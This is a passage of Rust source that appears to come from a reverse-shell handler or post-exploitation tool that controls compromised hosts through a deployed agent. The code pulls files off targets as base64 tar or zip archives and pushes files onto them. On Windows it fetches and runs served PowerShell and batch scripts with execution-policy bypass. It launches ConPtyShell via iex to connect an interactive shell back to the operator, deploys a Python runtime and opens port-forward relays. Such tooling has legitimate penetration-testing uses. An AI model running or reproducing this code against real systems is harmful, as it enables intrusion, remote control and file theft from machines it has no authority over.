        let spool_name = format!("{}.tgz", crate::util::rand_alpha(10).unwrap_or_default());
        let path = self.directory.join(&spool_name);
        let file = match std::fs::File::create(&path) {
            Ok(f) => f,
            Err(e) => {
                app.logger.error(&format!("download spool failed: {e}"));
                self.current_task = None;
                self.drive_tasks(app);
                return;
            }
        };
        self.agent_job = Some(AgentJob {
            purpose: AgentPurpose::DownloadStream,
            stdout_id,
            stderr_id,
            out: Vec::new(),
            err: Vec::new(),
            out_closed: false,
            err_closed: false,
            deadline: Some(Instant::now() + Duration::from_secs(app.options.timeout_long * 4)),
            max_capture: 1024 * 1024,
            truncated: false,
            spool: Some((path, file, 0)),
        });
    }

    /// Extract a spooled download and finish the task.
    fn finish_download_stream(
        &mut self,
        app: &mut App,
        error: Option<String>,
        spooled: Option<(PathBuf, std::fs::File, u64)>,
    ) {
        let Some(run) = self.current_task.take() else {
            return;
        };
        let TaskRun::Download {
            dest,
            open_after,
            mcp,
            items,
            ..
        } = run
        else {
            return;
        };
        if let Some(e) = error {
            app.logger
                .error(&format!("download stream ended with: {e}"));
        }
        // 3b: stream the archive off disk (no full RAM copy) and always
        // remove the spool file, on success AND on failure.
        let result = match spooled {
            Some((path, file, total)) => {
                drop(file);
                if total == 0 {
                    let _ = std::fs::remove_file(&path);
                    Err(crate::error::Error::Transfer(
                        "target returned no data".to_string(),
                    ))
                } else {
                    match std::fs::File::open(&path) {
                        Ok(file) => {
                            let decoder = flate2::read::GzDecoder::new(file);
                            let mut archive = tar::Archive::new(decoder);
                            let mut files = Vec::new();
                            let extract = (|| -> std::result::Result<(), String> {
                                for entry in archive
                                    .entries()
                                    .map_err(|e| format!("cannot read archive: {e}"))?
                                {
                                    let mut entry =
                                        entry.map_err(|e| format!("bad archive entry: {e}"))?;
                                    let path = entry
                                        .path()
                                        .map_err(|e| format!("bad archive path: {e}"))?
                                        .into_owned();
                                    if !crate::transfer::download::safe_entry_path(&path) {
                                        continue;
                                    }
                                    let out_path = dest.join(&path);
                                    let is_dir = entry.header().entry_type().is_dir();
                                    if is_dir {
                                        std::fs::create_dir_all(&out_path)
                                            .map_err(|e| format!("mkdir failed: {e}"))?;
                                        continue;
                                    }
                                    if let Some(parent) = out_path.parent() {
                                        std::fs::create_dir_all(parent)
                                            .map_err(|e| format!("mkdir failed: {e}"))?;
                                    }
                                    entry
                                        .unpack(&out_path)
                                        .map_err(|e| format!("extract failed: {e}"))?;
                                    files.push(out_path);
                                }
                                Ok(())
                            })();
                            let _ = std::fs::remove_file(&path);
                            match extract {
                                Ok(()) => Ok(files),
                                Err(e) => Err(crate::error::Error::Transfer(e)),
                            }
                        }
                        Err(e) => {
                            let _ = std::fs::remove_file(&path);
                            Err(crate::error::Error::Transfer(format!(
                                "cannot reopen spool: {e}"
                            )))
                        }
                    }
                }
            }
            None => Err(crate::error::Error::Transfer(
                "download spool missing".to_string(),
            )),
        };
        match result {
            Ok(files) => {
                if let Some(p) = mcp {
                    let list: Vec<String> = files.iter().map(|p| p.display().to_string()).collect();
                    app.mcp_complete_download(&p, Ok(list));
                } else {
                    for file in &files {
                        app.logger.info(&format!("Downloaded: {}", file.display()));
                    }
                }
                if open_after {
                    for file in files.iter().take(app.options.max_open_files) {
                        if let Err(e) = crate::transfer::open::open_item(file, false) {
                            app.logger.error(&format!("open failed: {e}"));
                        }
                    }
                }
            }
            Err(e) => {
                if let Some(p) = mcp {
                    app.mcp_complete_download(&p, Err(e.to_string()));
                } else {
                    app.logger.error(&format!("download failed: {e}"));
                }
            }
        }
        let _ = items;
        self.drive_tasks(app);
    }

    fn build_download_command(&self, items: &[String]) -> String {
        match self.os {
            Some(Os::Windows) => {
                // P5: ReadAllBytes takes exactly one path - a multi-file
                // request is zipped first (Compress-Archive, PS 5+) so the
                // host receives a single PK archive it knows how to extract.
                let paths: Vec<String> = items.iter().map(|p| p.replace('\'', "''")).collect();
                if items.len() > 1 {
                    // Guid-based name: GetTempFileName would leave a 0-byte
                    // .tmp residue on the target.
                    format!(
                        "powershell -NoProfile -Command \"$t=[IO.Path]::Combine([IO.Path]::GetTempPath(), [guid]::NewGuid().ToString() + '.zip'); \
                         Compress-Archive -Path @('{}') -DestinationPath $t -Force; \
                         [Convert]::ToBase64String([IO.File]::ReadAllBytes($t)); Remove-Item $t\"",
                        paths.join("','")
                    )
                } else {
                    let path = items
                        .first()
                        .map(|p| p.replace('\'', "''"))
                        .unwrap_or_default();
                    format!(
                        "powershell -NoProfile -Command \"[Convert]::ToBase64String([IO.File]::ReadAllBytes('{}'))\"",
                        path
                    )
                }
            }
            _ => {
                let mut quoted = Vec::new();
                for item in items {
                    if item.contains('*') || item.contains('?') || item.contains('[') {
                        quoted.push(item.clone());
                    } else {
                        quoted.push(util::shell_quote(item));
                    }
                }
                format!("tar czf - -- {} 2>/dev/null | base64", quoted.join(" "))
            }
        }
    }

    fn handle_task_result(&mut self, app: &mut App, outcome: PendingOutcome) {
        let Some(run) = self.current_task.take() else {
            return;
        };
        let failed = matches!(&outcome, PendingOutcome::Failed);
        let text = match outcome {
            PendingOutcome::Text(t) => t,
            PendingOutcome::Failed => String::new(),
        };
        match run {
            TaskRun::ExecPrint => {
                if !text.is_empty() {
                    let mut out = std::io::stdout();
                    let _ = out.write_all(text.as_bytes());
                    let _ = out.write_all(b"\n");
                    let _ = out.flush();
                }
            }
            TaskRun::ExecCollect { mcp } => {
                if failed {
                    app.mcp_complete_exec(
                        &mcp,
                        Err("exec failed or session not ready".to_string()),
                    );
                } else {
                    app.mcp_complete_exec(&mcp, Ok(text));
                }
            }
            TaskRun::Script | TaskRun::Spawn => {
                if !text.is_empty() {
                    let mut out = std::io::stdout();
                    let _ = out.write_all(text.as_bytes());
                    let _ = out.flush();
                }
            }
            TaskRun::Download {
                dest,
                open_after,
                mcp,
                items,
                win,
            } => {
                self.finish_download(app, &text, &dest, open_after, mcp, &items);
                if let Some(stage) = win {
                    app.stop_file_server(stage.server_id);
                }
            }
            TaskRun::Upload {
                files,
                remote_dir,
                index,
                stage,
                mcp,
                mut uploaded,
                follow_up,
                ..
            } => {
                // WinFetch cleanup on ANY failure path: the file server and
                // temp files used to leak when the marker exec failed outright.
                if failed {
                    if let UploadStage::WinFetch {
                        server_id,
                        temp_files,
                        ..
                    } = stage
                    {
                        app.stop_file_server(server_id);
                        for path in &temp_files {
                            let _ = std::fs::remove_file(path);
                        }
                    }
                    app.logger.error("upload command failed");
                    if let Some(p) = mcp {
                        app.mcp_complete_upload(&p, Err("upload failed".to_string()));
                    }
                } else {
                    match stage {
                        UploadStage::WinFetch {
                            server_id,
                            temp_files,
                            destination,
                            filenames,
                        } => {
                            app.stop_file_server(server_id);
                            for path in &temp_files {
                                let _ = std::fs::remove_file(path);
                            }
                            if text.contains("DOWNLOAD OK") && text.contains("UNZIP OK") {
                                for name in &filenames {
                                    let path = format!("{}\\{}", destination, name);
                                    uploaded.push(path.clone());
                                    app.logger.info(&format!("Uploaded: \"{}\"", path));
                                }
                                self.resume_upload(
                                    app,
                                    files,
                                    remote_dir,
                                    index + 1,
                                    mcp,
                                    uploaded,
                                    follow_up,
                                );
                            } else {
                                let what = if text.contains("DOWNLOAD OK") {
                                    "Data unpacking failed"
                                } else {
                                    "Data transfer failed"
                                };
                                app.logger.error(what);
                                if let Some(p) = mcp {
                                    app.mcp_complete_upload(&p, Err(what.to_string()));
                                }
                                self.resume_upload(
                                    app,
                                    files,
                                    remote_dir,
                                    index + 1,
                                    None,
                                    uploaded,
                                    follow_up,
                                );
                            }
                        }
                        UploadStage::Chunks {
                            temp_path,
                            dest_path,
                            is_archive,
                            remote_dir: rdir,
                            b64,
                            offset,
                        } => {
                            // Append the next chunk, or finalize when done.
                            let chunk = app.options.upload_chunk_size.max(4096) * 4 / 3 + 16;
                            if offset >= b64.len() {
                                let cmd = if is_archive {
                                    format!(
                                        "base64 -d < {} | tar xzf - -C {} && rm -f {}",
                                        util::shell_quote(&temp_path),
                                        util::shell_quote(&rdir),
                                        util::shell_quote(&temp_path)
                                    )
                                } else {
                                    format!(
                                        "base64 -d < {} > {} && rm -f {}",
                                        util::shell_quote(&temp_path),
                                        util::shell_quote(&dest_path),
                                        util::shell_quote(&temp_path)
                                    )
                                };
                                if let Some(TaskRun::Upload { stage, .. }) =
                                    self.current_task.as_mut()
                                {
                                    *stage = UploadStage::Finalize {
                                        temp_path,
                                        dest_path,
                                        is_archive,
                                        remote_dir: rdir,
                                    };
                                }
                                self.start_marker_exec(
                                    app,
                                    &cmd,
                                    PendingKindTag::Task,
                                    app.options.timeout_long,
                                    MAX_CAPTURE,
                                );
                                return;
                            }
                            let end = (offset + chunk).min(b64.len());
                            let piece = &b64[offset..end];
                            let cmd = format!(
                                "printf '%s\\n' '{}' | base64 -d >> {}",
                                piece,
                                util::shell_quote(&temp_path)
                            );
                            if let Some(TaskRun::Upload {
                                stage:
                                    UploadStage::Chunks {
                                        offset: off_slot, ..
                                    },
                                ..
                            }) = self.current_task.as_mut()
                            {
                                *off_slot = end;
                            }
                            self.start_marker_exec(
                                app,
                                &cmd,
                                PendingKindTag::Task,
                                app.options.timeout_short,
                                MAX_CAPTURE,
                            );
                            return;
                        }
                        UploadStage::Finalize {
                            dest_path,
                            is_archive,
                            remote_dir: rdir,
                            ..
                        } => {
                            if is_archive {
                                uploaded.push(rdir);
                            } else {
                                uploaded.push(dest_path);
                            }
                            self.resume_upload(
                                app,
                                files,
                                remote_dir,
                                index + 1,
                                mcp,
                                uploaded,
                                follow_up,
                            );
                        }
                    }
                }
            }
            TaskRun::ChangeCwd { path } => {
                self.apply_cwd_result(app, &text, &path);
            }
            TaskRun::Standalone { dest } => match dest {
                None => {
                    // libc detection result.
                    if text.contains("ld-musl") {
                        self.libc = Some("musl".to_string());
                    } else {
                        self.libc = Some("glibc".to_string());
                    }
                    let Some(key) = self.standalone_url_key() else {
                        app.logger.error(&format!(
                            "Failed to deploy standalone python for {} {} ({})",
                            self.system,
                            self.arch,
                            self.libc.clone().unwrap_or_default()
                        ));
                        self.fallback_readline(app);
                        return;
                    };
                    let url = crate::modules::urls::url(key).unwrap_or("").to_string();
                    if url.is_empty() {
                        app.logger.error("No standalone python URL available");
                        self.fallback_readline(app);
                        return;
                    }
                    app.logger
                        .info("Deploying standalone python for the agent...");
                    self.tasks.push_back(Task::Upload {
                        items: vec![url],
                        remote_dir: None,
                        mcp: None,
                        follow_up: Some(FollowUp::StandalonePython),
                    });
                }
                Some(dest) => {
                    let path = text.trim().to_string();
                    if !path.starts_with('/') {
                        app.logger.error(&format!(
                            "Failed to deploy standalone python for {} {} ({})",
                            self.system,
                            self.arch,
                            self.libc.clone().unwrap_or_default()
                        ));
                        self.fallback_readline(app);
                        return;
                    }
                    app.logger
                        .info(&format!("Standalone python deployed: {path}"));
                    self.standalone_python = Some(path.clone());
                    let marker = self.session_dir(app).join("standalone_python");
                    let _ = std::fs::write(&marker, &path);
                    self.python_bin = Some(path);
                    self.upgrade_attempted = true;
                    self.boot_steps.push_back(BootStep::PythonVersion);
                    self.boot_steps.push_back(BootStep::Done);
                    self.next_boot_step(app);
                    let _ = dest;
                }
            },
        }
        self.drive_tasks(app);
    }

    #[allow(clippy::too_many_arguments)]
    fn resume_upload(
        &mut self,
        app: &mut App,
        files: Vec<UploadFile>,
        remote_dir: String,
        index: usize,
        mcp: Option<McpPending>,
        mut uploaded: Vec<String>,
        follow_up: Option<FollowUp>,
    ) {
        if index >= files.len() {
            // Run any queued follow-up action before reporting completion.
            if let Some(FollowUp::UpgradeConPty { shell_cmd }) = follow_up {
                if let Some(path) = uploaded.first().cloned() {
                    self.current_task = Some(TaskRun::ExecPrint);
                    self.run_conpty_shell(app, &path, shell_cmd);
                    return;
                }
            }
            if let Some(FollowUp::StandalonePython) = follow_up {
                if let Some(dest) = uploaded.first().cloned() {
                    self.run_standalone_extract(app, &dest);
                    return;
                }
            }
            self.uploaded_paths.extend(uploaded.iter().cloned());
            if let Some(p) = mcp {
                app.mcp_complete_upload(&p, Ok(uploaded.clone()));
            }
            return;
        }
        self.current_task = Some(TaskRun::Upload {
            files,
            remote_dir,
            index,
            stage: UploadStage::Finalize {
                temp_path: String::new(),
                dest_path: String::new(),
                is_archive: false,
                remote_dir: String::new(),
            },
            mcp,
            uploaded: std::mem::take(&mut uploaded),
            follow_up,
            stream: None,
        });
        self.start_next_upload(app);
    }

    /// Final per-session directory (basedir/sessions/<safe name>).
    fn session_dir(&self, app: &App) -> PathBuf {
        let safe = self.name.replace(['/', '\\'], "_");
        app.options.basedir.join("sessions").join(&safe)
    }

    /// Map system/arch/libc to the standalone python URL key.
    fn standalone_url_key(&self) -> Option<&'static str> {
        let sys = self.system.to_ascii_lowercase();
        let arch = self.arch.to_ascii_lowercase();
        match sys.as_str() {
            "linux" => {
                let libc = self.libc.clone().unwrap_or_else(|| "glibc".to_string());
                match (arch.as_str(), libc.as_str()) {
                    ("x86_64", "musl") => Some("python_linux_x86_64_musl"),
                    ("x86_64", _) => Some("python_linux_x86_64_glibc"),
                    ("aarch64", "musl") => Some("python_linux_aarch64_musl"),
                    ("aarch64", _) => Some("python_linux_aarch64_glibc"),
                    _ => None,
                }
            }
            "darwin" => match arch.as_str() {
                "x86_64" => Some("python_macos_x86_64"),
                "arm64" | "aarch64" => Some("python_macos_aarch64"),
                _ => None,
            },
            _ => None,
        }
    }

    /// Attempt standalone Python deployment when the remote Python is missing
    /// (mirrors the Python standalone fallback and `.noagent` handling).
    fn start_standalone_python(&mut self, app: &mut App) {
        if self.upgrade_standalone_attempted {
            app.logger.error("Cannot deploy agent...");
            self.fallback_readline(app);
            return;
        }
        self.upgrade_standalone_attempted = true;
        // Reuse a standalone python from a previous shell on this host.
        let reuse = self.session_dir(app).join("standalone_python");
        if let Ok(text) = std::fs::read_to_string(&reuse) {
            let path = text.trim().to_string();
            if path.starts_with('/') {
                app.logger.info(&format!(
                    "Reusing standalone python from previous shell: {path}"
                ));
                self.standalone_python = Some(path.clone());
                self.python_bin = Some(path);
                self.upgrade_attempted = true;
                self.boot_steps.push_back(BootStep::PythonVersion);
                self.boot_steps.push_back(BootStep::Done);
                self.next_boot_step(app);
                return;
            }
        }
        if self.session_dir(app).join(".noagent").exists() {
            app.logger
                .warn("Agent deployment disabled by .noagent marker");
            self.fallback_readline(app);
            return;
        }
        // First: detect the libc flavor (Linux).
        self.current_task = Some(TaskRun::Standalone { dest: None });
        self.start_marker_exec(
            app,
            "ldd /bin/sh 2>/dev/null | head -1",
            PendingKindTag::Task,
            app.options.timeout_short,
            MAX_CAPTURE,
        );
    }

    /// Extract the uploaded standalone archive and get the python executable.
    fn run_standalone_extract(&mut self, app: &mut App, dest: &str) {
        let dir = match dest.rsplit_once('/') {
            Some((d, _)) => d.to_string(),
            None => ".".to_string(),
        };
        // Injection guard: dest/dir came from target-controlled temp paths.
        let q_dest = util::shell_quote(dest);
        let q_dir = util::shell_quote(&dir);
        let cmd = format!(
            "tar -xzf {q_dest} -C {q_dir} 2>/dev/null && rm -f {q_dest} && {q_dir}/python/bin/python3 -c \"import sys;print(sys.executable)\""
        );
        self.current_task = Some(TaskRun::Standalone {
            dest: Some(dest.to_string()),
        });
        self.start_marker_exec(
            app,
            &cmd,
            PendingKindTag::Task,
            app.options.timeout_long,
            MAX_CAPTURE,
        );
    }

    /// Invoke ConPtyShell after its upload (Windows upgrade path).
    fn run_conpty_shell(&mut self, app: &mut App, path: &str, shell_cmd: bool) {
        let shell_type = if shell_cmd { "cmd" } else { "powershell" };
        let path_ps = path.replace('\'', "''");
        let cmd = format!(
            "powershell -nop -ep bypass -c \"iex(get-content '{}' -raw); \
             Invoke-ConPtyShell -RemoteIp {} -RemotePort {} -Rows 24 -Cols 80 -CommandLine {}\"",
            path_ps, self.local_host, self.local_port, shell_type
        );
        app.logger
            .info("Invoking ConPtyShell; a new PTY session should connect back");
        self.start_marker_exec(
            app,
            &cmd,
            PendingKindTag::Task,
            app.options.timeout_short,
            MAX_CAPTURE,
        );
    }

    /// Queue the initial framed upload payload with flow control.
    fn stream_upload_chunk(&mut self, data: &[u8]) {
        let pos = data.len().min(UPLOAD_STREAM_CHUNK);
        self.send_bytes(&data[..pos]);
        if let Some(TaskRun::Upload { stream, .. }) = self.current_task.as_mut() {
            *stream = Some(UploadStream {
                data: data.to_vec(),
                pos,
            });
        }
    }

    fn take_upload_stream(&mut self) -> Option<UploadStream> {
        match self.current_task.as_mut() {
            Some(TaskRun::Upload { stream, .. }) => stream.take(),
            _ => None,
        }
    }

    fn restore_upload_stream(&mut self, stream: Option<UploadStream>) {
        if let Some(TaskRun::Upload { stream: slot, .. }) = self.current_task.as_mut() {
            *slot = stream;
        }
    }

    /// Continue a flow-controlled upload after the socket drained.
    pub fn pump_upload_stream(&mut self) {
        let Some(mut st) = self.take_upload_stream() else {
            return;
        };
        if st.pos < st.data.len() && self.outbuf.len() < UPLOAD_STREAM_CHUNK {
            let end = (st.pos + UPLOAD_STREAM_CHUNK).min(st.data.len());
            self.send_bytes(&st.data[st.pos..end]);
            st.pos = end;
        }
        self.restore_upload_stream(Some(st));
    }

    fn start_next_upload(&mut self, app: &mut App) {
        let Some(TaskRun::Upload {
            files,
            remote_dir,
            index,
            ..
        }) = self.current_task.as_mut()
        else {
            return;
        };
        let index = *index;
        let Some(item) = files.get(index).cloned() else {
            self.current_task = None;
            self.drive_tasks(app);
            return;
        };
        let _ = remote_dir;
        // Delegate to dedicated upload streams when the agent is available.
        if self.agent && self.os == Some(Os::Unix) {
            let dest = format!("{}/{}", self.current_task_remote_dir(), item.filename);
            let temp = format!("{}.part", dest);
            let cmd = format!("base64 -d > {}", util::shell_quote(&temp));
            let b64 = {
                use base64::Engine;
                base64::engine::general_purpose::STANDARD.encode(&item.data)
            };
            let stdin_id = self.next_stream_id();
            let stdout_id = self.next_stream_id();
            let stderr_id = self.next_stream_id();
            if let Ok(frame) =
                messenger::exec_frame(b'S', stdin_id, stdout_id, stderr_id, cmd.as_bytes())
            {
                self.send_tlv_frame(&frame);
            }
            // Build the full framed payload once, then stream it with flow
            // control so the socket outbuf never exceeds its bound.
            let mut data = Vec::new();
            for chunk in b64
                .as_bytes()
                .chunks(messenger::MAX_PAYLOAD - messenger::STREAM_BYTES)
            {
                if let Ok(frame) = messenger::stream_frame(stdin_id, chunk) {
                    // Streamed upload data rides the same encrypted channel.
                    data.extend_from_slice(&self.wrap_frame(&frame));
                }
            }
            if let Ok(frame) = messenger::stream_frame(stdin_id, &[]) {
                data.extend_from_slice(&self.wrap_frame(&frame));
            }
            self.stream_upload_chunk(&data);
            self.agent_job = Some(AgentJob {
                purpose: AgentPurpose::Upload,
                stdout_id,
                stderr_id,
                out: Vec::new(),
                err: Vec::new(),
                out_closed: false,
                err_closed: false,
                deadline: Some(
                    Instant::now() + Duration::from_secs(app.options.timeout_long.max(1)),
                ),
                max_capture: MAX_CAPTURE,
                truncated: false,
                spool: None,
            });
            // Record stage for finalize.
            let rdir = self.current_task_remote_dir();
            if let Some(TaskRun::Upload { stage, .. }) = self.current_task.as_mut() {
                *stage = UploadStage::Finalize {
                    temp_path: temp.clone(),
                    dest_path: dest.clone(),
                    is_archive: item.is_archive,
                    remote_dir: rdir,
                };
            }
            return;
        }
        // Windows targets use the zip + batch script flow.
        if self.os == Some(Os::Windows) {
            if self.start_windows_upload(app, &item) {
                return;
            }
            app.logger
                .error("upload failed; falling back to Unix commands");
        }
        // Non-agent fallback. Small payloads go in one marker command; large
        // payloads stream in `upload_chunk_size` base64 chunks (Python style).
        use base64::Engine;
        let b64 = base64::engine::general_purpose::STANDARD.encode(&item.data);
        let remote_dir = self.current_task_remote_dir();
        let dest = format!("{}/{}", remote_dir, item.filename);
        let chunk_cap = app.options.upload_chunk_size.max(4096) * 4 / 3 + 16;
        if b64.len() > chunk_cap {
            let temp = format!(
                "{}/{}.part",
                remote_dir,
                util::rand_alpha(8).unwrap_or_default()
            );
            let cmd = format!(": > {}", util::shell_quote(&temp));
            if let Some(TaskRun::Upload { stage, .. }) = self.current_task.as_mut() {
                *stage = UploadStage::Chunks {
                    temp_path: temp,
                    dest_path: dest.clone(),
                    is_archive: item.is_archive,
                    remote_dir: remote_dir.clone(),
                    b64,
                    offset: 0,
                };
            }
            self.start_marker_exec(
                app,
                &cmd,
                PendingKindTag::Task,
                app.options.timeout_short,
                MAX_CAPTURE,
            );
            return;
        }
        let cmd = if item.is_archive {
            format!(
                "printf '%s' '{}' | base64 -d | tar xzf - -C {}",
                b64,
                util::shell_quote(&remote_dir)
            )
        } else {
            let parent = match dest.rsplit_once('/') {
                Some((d, _)) if !d.is_empty() => d.to_string(),
                _ => String::new(),
            };
            let mkdir = if parent.is_empty() {
                String::new()
            } else {
                format!("mkdir -p {} && ", util::shell_quote(&parent))
            };
            format!(
                "{}printf '%s' '{}' | base64 -d > {}",
                mkdir,
                b64,
                util::shell_quote(&dest)
            )
        };
        if let Some(TaskRun::Upload { stage, .. }) = self.current_task.as_mut() {
            *stage = UploadStage::Finalize {
                temp_path: String::new(),
                dest_path: dest,
                is_archive: item.is_archive,
                remote_dir,
            };
        }
        self.start_marker_exec(
            app,
            &cmd,
            PendingKindTag::Task,
            app.options.timeout_long,
            MAX_CAPTURE,
        );
    }

    /// Serve a local helper file through the HTTP file server and return
    /// its URL plus the server id.
    pub(crate) fn serve_helper(
        &mut self,
        app: &mut App,
        path: &std::path::Path,
    ) -> Option<(String, u32)> {
        let prefix = util::rand_alpha(8).ok()?;
        let id = app
            .start_file_server(
                &[path.display().to_string()],
                &self.local_host,
                None,
                Some(&prefix),
                false,
                None,
            )
            .ok()??;
        let server = app.fileservers.get(&id)?;
        let base = format!("http://{}:{}", self.local_host, server.port);
        let url_path = server
            .items
            .first()
            .map(|i| i.url_path.clone())
            .unwrap_or_default();
        Some((format!("{base}{url_path}"), id))
    }

    /// Serve two helper files and return both URLs plus the server id.
    fn serve_helpers(
        &mut self,
        app: &mut App,
        first: &std::path::Path,
        second: &std::path::Path,
    ) -> Option<((String, String), u32)> {
        let prefix = util::rand_alpha(8).ok()?;
        let id = app
            .start_file_server(
                &[first.display().to_string(), second.display().to_string()],
                &self.local_host,
                None,
                Some(&prefix),
                false,
                None,
            )
            .ok()??;
        let server = app.fileservers.get(&id)?;
        let base = format!("http://{}:{}", self.local_host, server.port);
        let mut urls = server.items.iter().map(|i| format!("{base}{}", i.url_path));
        let first_url = urls.next()?;
        let second_url = urls.next()?;
        Some(((first_url, second_url), id))
    }

    /// Build the Windows download flow: PowerShell zip script served through
    /// the HTTP file server (mirrors the Python Windows download branch).
    /// Returns `None` for non-Windows or agent sessions.
    fn build_windows_download(
        &mut self,
        app: &mut App,
        items: &[String],
        _dest: &std::path::Path,
    ) -> (Option<String>, Option<WinStage>) {
        if self.os != Some(Os::Windows) || self.agent {
            return (None, None);
        }
        let remote_paths: Vec<String> = items
            .iter()
            .map(|p| p.trim_matches('"').to_string())
            .collect();
        let archive = format!(
            "$env:TEMP\\{}.zip",
            util::rand_alpha(10).unwrap_or_default()
        );
        let script = crate::transfer::windows::zip_script(&remote_paths, &archive);
        let ps1 = match crate::transfer::windows::write_temp_file("ps1", &script) {
            Ok(p) => p,
            Err(e) => {
                app.logger
                    .error(&format!("download preparation failed: {e}"));
                return (None, None);
            }
        };
        let name = ps1
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        let Some((url, server_id)) = self.serve_helper(app, &ps1) else {
            app.logger.error("File server failed to start for download");
            let _ = std::fs::remove_file(&ps1);
            return (None, None);
        };
        let run =
            format!("powershell -nop -ep bypass -File \"%TEMP%\\{name}\"&del \"%TEMP%\\{name}\"");
        let cmd = crate::transfer::windows::fetch_and_run(&url, &name, &run);
        (
            Some(cmd),
            Some(WinStage {
                server_id,
                temp_files: vec![ps1],
            }),
        )
    }

    /// Upload one prepared item to a Windows target via zip + batch script.
    fn start_windows_upload(&mut self, app: &mut App, item: &UploadFile) -> bool {
        let destination = self.current_task_remote_dir();
        let zip_path = match crate::transfer::windows::pack_zip(std::slice::from_ref(item)) {
            Ok(p) => p,
            Err(e) => {
                app.logger.error(&format!("upload packing failed: {e}"));
                return false;
            }
        };
        let bat_content = crate::transfer::windows::upload_bat(
            "",
            &format!(
                "%TEMP%\\{}.zip",
                zip_path
                    .file_stem()
                    .map(|n| n.to_string_lossy().into_owned())
                    .unwrap_or_else(|| "upload".to_string())
            ),
            &destination,
        );
        // The zip URL is only known once the server runs; pass a placeholder
        // and rewrite it below.
        let bat_path = match crate::transfer::windows::write_temp_file("bat", &bat_content) {
            Ok(p) => p,
            Err(e) => {
                app.logger.error(&format!("upload preparation failed: {e}"));
                let _ = std::fs::remove_file(&zip_path);
                return false;
            }
        };
        let Some(((zip_url, bat_url), server_id)) = self.serve_helpers(app, &zip_path, &bat_path)
        else {
            app.logger.error("File server failed to start for upload");
            let _ = std::fs::remove_file(&zip_path);
            let _ = std::fs::remove_file(&bat_path);
            return false;
        };
        // Rewrite the batch with the real zip URL.
        // zip_dest must be a FILE, never the %TEMP% directory itself
        // (the batch script runs `del /q` on it).
        let zip_dest = format!(
            "%TEMP%\\{}.zip",
            zip_path
                .file_stem()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_else(|| "upload".to_string())
        );
        let bat_content = crate::transfer::windows::upload_bat(&zip_url, &zip_dest, &destination);
        if std::fs::write(&bat_path, bat_content).is_err() {
            app.logger.error("upload preparation failed");
            app.stop_file_server(server_id);
            let _ = std::fs::remove_file(&zip_path);
            let _ = std::fs::remove_file(&bat_path);
            return false;
        }
        let bat_url = {
            // The URL path is based on the file name, which did not change.
            let name = bat_path
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            let server = app.fileservers.get(&server_id);
            match server.and_then(|s| {
                s.items
                    .iter()
                    .find(|i| i.url_path.ends_with(&name))
                    .map(|i| i.url_path.clone())
            }) {
                Some(path) => {
                    let base = match bat_url.rfind('/') {
                        Some(pos) => bat_url[..pos].to_string(),
                        None => bat_url.clone(),
                    };
                    format!("{base}{path}")
                }
                None => bat_url,
            }
        };
        let bat_name = bat_path
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        let run = format!("\"%TEMP%\\{bat_name}\"&del \"%TEMP%\\{bat_name}\"");
        let cmd = crate::transfer::windows::fetch_and_run(&bat_url, &bat_name, &run);
        if let Some(TaskRun::Upload { stage, .. }) = self.current_task.as_mut() {
            *stage = UploadStage::WinFetch {
                server_id,
                temp_files: vec![zip_path, bat_path],
                destination,
                filenames: vec![item.filename.clone()],
            };
        }
        self.start_marker_exec(
            app,
            &cmd,
            PendingKindTag::Task,
            app.options.timeout_long,
            MAX_CAPTURE,
        );
        true
    }

    /// Open a port forwarding tunnel: allocate three agent streams, send the
    /// Python relay code, and register the routing entry.
    pub fn open_portfwd_tunnel(
        &mut self,
        app: &mut App,
        conn_id: u64,
        rhost: &str,
        rport: u16,
        buf_size: usize,
    ) -> std::result::Result<[u8; 2], String> {
        if !self.agent {
            return Err("agent is not deployed".to_string());
        }
        let stdin_id = self.next_stream_id();
        let stdout_id = self.next_stream_id();
        let stderr_id = self.next_stream_id();
        let code = crate::portfwd::relay_code(rhost, rport, buf_size);
        let frame = messenger::exec_frame(b'P', stdin_id, stdout_id, stderr_id, code.as_bytes())
            .map_err(|e| format!("exec frame failed: {e}"))?;
        self.send_tlv_frame(&frame);
        // The relay writes responses to stdout_stream and errors to
        // stderr_stream; register BOTH or the tunnel is one-way. The stdin
        // id rides along so EOF frames can be sent from the session itself.
        self.portfwd_streams
            .insert(u16::from_be_bytes(stdout_id), (conn_id, false, stdin_id));
        self.portfwd_streams
            .insert(u16::from_be_bytes(stderr_id), (conn_id, true, stdin_id));
        let _ = app;
        Ok(stdin_id)
    }

    fn current_task_remote_dir(&self) -> String {
        if let Some(TaskRun::Upload { remote_dir, .. }) = &self.current_task {
            remote_dir.clone()
        } else {
            ".".to_string()
        }
    }

    fn finish_agent_job(&mut self, app: &mut App, error: Option<String>) {
        let Some(job) = self.agent_job.take() else {
            return;
        };
        if job.truncated {
            app.logger
                .warn("Agent command output exceeded capture limit and was truncated");
        }
        let out = decode_lossy(&job.out).trim_end().to_string();
        let err = decode_lossy(&job.err).trim_end().to_string();
        if let Some(e) = &error {
            app.logger.debug(&format!("agent job ended with: {e}"));
        }
        match job.purpose {
            AgentPurpose::DownloadStream => {
                // Extract the spooled archive (job already taken).
                self.finish_download_stream(app, error, job.spool);
                return;
            }
            AgentPurpose::Print => {
                // Output already streamed to stdout; drop the finished task.
                self.current_task = None;
            }
            AgentPurpose::Upload => {
                // Finalize upload: move/extract the temp file.
                let finalize = match self.current_task.take() {
                    Some(TaskRun::Upload {
                        files,
                        remote_dir,
                        index,
                        stage,
                        mcp,
                        uploaded,
                        follow_up,
                        ..
                    }) => {
                        let (temp_path, dest_path, is_archive, rdir) = match stage {
                            UploadStage::Finalize {
                                temp_path,
                                dest_path,
                                is_archive,
                                remote_dir: rdir,
                            } => (temp_path, dest_path, is_archive, rdir),
                            // Windows fetch and chunked stages never reach
                            // agent finalize.
                            UploadStage::WinFetch { .. } | UploadStage::Chunks { .. } => {
                                self.current_task = None;
                                self.drive_tasks(app);
                                return;
                            }
                        };
                        let cmd = if is_archive {
                            format!(
                                "tar xzf {} -C {} && rm -f {}",
                                util::shell_quote(&temp_path),
                                util::shell_quote(&rdir),
                                util::shell_quote(&temp_path)
                            )
                        } else {
                            // Nested member paths need their parent directories.
                            let parent = match dest_path.rsplit_once('/') {
                                Some((d, _)) if !d.is_empty() => d.to_string(),
                                _ => String::new(),
                            };
                            let mkdir = if parent.is_empty() {
                                String::new()
                            } else {
